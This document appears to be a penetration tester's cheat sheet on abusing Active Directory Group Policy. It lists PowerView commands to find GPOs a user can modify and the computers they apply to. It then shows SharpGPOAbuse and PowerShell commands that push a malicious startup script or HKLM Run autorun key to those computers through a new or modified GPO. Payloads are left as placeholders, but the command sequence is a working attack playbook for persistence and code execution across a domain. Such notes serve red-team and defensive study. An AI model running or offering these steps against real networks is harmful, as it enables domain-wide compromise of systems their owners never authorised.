# Enumerate targets

## Powerview

```
Get-DomainGPO
```

* Enumerate GPOs where the principal has modify privileges. 

```
Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match "CreateChild|WriteProperty" }
```

* Resolve the GPO name and SID

```
Get-DomainGPO -Identity "<objectDN>"
ConvertFrom-SID <SID>
```

* Enumerate the OU and computers that the GPO is applied to 

```
Get-DomainOU -GPLink "<GUID>" 
Get-DomainComputer -SearchBase "<Distinguished name of OU>" 
```

# Modify the GPO

## SharpGPOAbuse

https://github.com/FSecureLABS/SharpGPOAbuse

```
SharpGPOAbuse <AttackType> <AttackOptions> 
```

* Example Computer Startup Script

https://github.com/FSecureLABS/SharpGPOAbuse?tab=readme-ov-file#configuring-a-user-or-computer-logon-script

```
SharpGPOAbuse.exe --AddComputerScript --ScriptName StartupScript.bat --ScriptContents "<malicous command to run>" --GPOName "<GPONAME>"
```

* Example ScriptContents to run a file on a share

```
Start /b <filepath>.exe
```

# Create a GPO

## Enumerate privilges

* Look for users/groups who can create new GPOs in the domain. 
    * Create groupPolicyContainer objects




* When a GPO is created it needs to be linked to an OU via write gPlink privileges

## Create a GPO with PowerShell

* If the PowerShell RSAT module is installed, can use the `New-GPO` cmdlet to create a GPO that adds a HKLM autorun key.

```
New-GPO -Name <name>
Set-GPPrefRegistryValue -name <name of GPO> -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value <malicious command to run> -Type ExpandString
```

* Example malicious command:

```
C:\Windows\System32\cmd.exe /c <malicious payload>
```

* Link the GPO

```
Get-GPO -Name <name of GPO> | New-GPLink -Target "<OU>"
```
